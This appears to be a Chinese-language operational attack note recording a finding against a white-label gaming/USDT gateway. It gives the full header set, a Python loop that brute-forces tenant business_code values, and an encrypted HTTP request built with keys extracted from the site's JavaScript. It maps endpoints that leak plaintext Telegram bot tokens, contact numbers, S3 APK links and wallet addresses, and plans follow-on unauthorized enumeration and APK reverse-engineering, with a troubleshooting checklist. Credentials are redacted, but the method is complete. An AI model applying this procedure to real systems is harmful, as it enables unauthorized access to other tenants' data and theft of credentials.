# 白标网关 business_code 值域盲扩 → 命中未收录租户并读出明文 Telegram bot token
（task#13 / finding#113 沉淀；目标域名与租户码示例保留，凭据全部脱敏）

## 0. 一句话
在已确认「不带 authorization_jwt 即放行」的白标网关只读面上，**business_code 是纯客户端头、
值域不受服务端约束**。按大整数段盲扩可命中与已知段完全无关的独立租户，零凭据读出其站点配置，
其中 `tg_login_boot` 直接给出明文 Telegram bot token。

## 1. 前置
- 已具备该网关的 aes_data 信封能力（密钥从当前站 `/js/app.<hash>.js` 字符串表解出）。
- 已确认鉴权断层：不带 `authorization_jwt` → 200；带任意非空值 → 402。
- 业务头集（缺一个即 `Request forbid.`）：
  ```
  Content-Type: application/json
  business_code: <租户码>        ← 唯一要改的变量
  version: 1.0.0
  source: h5
  business: <照抄 bundle 默认值>
  timezone: Asia/Shanghai
  language: zh-CN
  content_language: zh-CN
  device_id: <32 hex，固定>
  origin / referer: https://<目标域名>/
  ```

## 2. 识别「存在另一批租户段」的信号
默认 business_code 只代表默认租户。线索来自配置正文：
- `customer.domain` 内的 `ent_id`（客服系统租户号），可能与网关租户码完全不同的位数；
- `tg_login_boot[].id` 的 bot 命名（如 `tzgame_*` 与站名无关）；
- `app_link` 的 S3 桶名、活动 id 段分布。

本例：客服 `ent_id=12` 远小于已知 `300010xx` 段，且 bot 名与站名无关 ⇒ 推断存在另一运营方的租户段。

## 3. 盲扩策略（控制请求量）
```python
seeds = [
    50001000, 50001001, 50001002, 50001003,      # 大整数段（靠近推断值）
    10001000, 10001010, 20001000, 20001010,      # 其它量级
    30000001, 30000030, 30001041, 30001080,      # 已知段两侧外扩
    29999999, 99999998,                          # 边界值
]
for bc in seeds:
    d = dec(call("/active-api/v1/active/list", bc))     # 轻接口，空租户返回 {"list":[]}
    if d.get("list"):
        print("HIT", bc, len(d["list"]))
    time.sleep(1.0)                                      # 遇 429 指数退避 5→10→30→60s
```
- 判据接口用最轻的 `active/list`；服务端对不存在租户是**静默空列表**，不报错。
- 总请求量级控制在数百发；本例约 300 发，唯一命中 `50001001`。
- 对照组（全部 `{"list":[]}`，用于证明命中不是默认行为）：
  `50001000 / 50001002 / 30001041..30001080 / 30000001..30000030 / 29999999 / 99999998 / 10001000..10001010 / 20001000..20001010`

## 4. 命中后的取数顺序（全部不带 jwt）
| 接口 | 关键字段 | 价值 |
|---|---|---|
| `/common-api/common/getSiteSetting` | `tg_login_boot[]`（url/token/id）、`customer.domain`、`app_link.android`、`official_channel` | **明文 bot token**、独立客服系统入口、新 S3 桶 |
| `/common-api/common/getCustomerList` | TG 号、WhatsApp 号 | 运营/客服联系方式 |
| `/game-api-mic/api/v1/game/getGameList` | `total`、`game_list[]`、hash 类游戏的 `ext_json` | 供应商目录；`ext_json` 明文含链上 USDT 收款地址 |
| `/active-api/v1/active/list` | 活动 id/名称/赠送规则 | 运营口径 |

### 4.1 请求示例（getSiteSetting）
```http
POST /common-api/common/getSiteSetting HTTP/1.1
Host: <目标域名>
business_code: 50001001
version: 1.0.0
source: h5
business: <bundle 默认值>
timezone: Asia/Shanghai
language: zh-CN
content_language: zh-CN
device_id: 0f9c2b7a1c0d4e5f8a9b0c1d2e3f4a5b
origin: https://<目标域名>
referer: https://<目标域名>/
Content-Type: application/json

{"aes_data":"<AES-256-GCM(key, {}) base64url(iv||ct||tag)>"}
```
响应：`200 {"code":200,"message":"success","data":{"aes_data":"..."}}` → 本地 AES-256-GCM 解密。

### 4.2 本目标解出的敏感项（已脱敏，仅说明字段位置）
```json
{
  "tg_login_boot": [
    {"url":"h5.usdt-dev.com",  "token":"<REDACTED>", "id":"tzgame_test_bot"},
    {"url":"h5.usdt-test.com", "token":"<REDACTED>", "id":"tzgame_test2_bot"},
    {"url":"h5.usdt-prod.com", "token":"<REDACTED>", "id":"tzgame_bot"}
  ],
  "customer": {"domain":"https://chat.<客服域>:51006/chatIndex?kefu_id=<kefu>&ent_id=12"},
  "app_link": {"android":"https://<新S3桶>.s3.ap-east-1.amazonaws.com/app-<名>-release.apk"}
}
```
`getCustomerList` 解出：官方频道/综合管理/财务号、客服/代理号、WhatsApp `<REDACTED>`。
`getGameList` 解出：`total=958`；hash 类游戏 `ext_json` 内含 `TRON` 地址 `<REDACTED>`。

## 5. 后续衔接
- 客服系统入口 → 按 `ent_id` 未授权遍历（`/notice?ent_id=` 一类）。
- APK 桶 → 拉包做前端逆向，通常拿到同一套密钥与下一批租户线索。
- bot token → 只做 `getMe` 级只读验证，不做任何 setWebhook/sendMessage 等写操作。

## 6. 失败原因速查
1. 带了 authorization_jwt（非空）→ 402，先删头。
2. 业务头不全 / `business` 值不是当前站 bundle 里的 → `Request forbid.`。
3. 密钥取自别站 → MAC check failed。
4. 429 → 退避 + 收敛 seeds。
5. 把 `{"list":[]}` 当接口失效而放弃 —— 空即「该租户无配置」，继续换码。
6. 值域推断错：编码段不是连续整数时，用 `ent_id`/渠道号位数做量级锚点，而不是穷举。

## 7. 边界
纯未授权只读。`/admin-api/*`、`/agent-api/*`、`/finance-api/*`、`/user-api/*` 同信封仍 401；
无写、无上传、无命令执行、无隧道。产出定性为「跨租户只读泄露 + 新增凭据与外联资产」。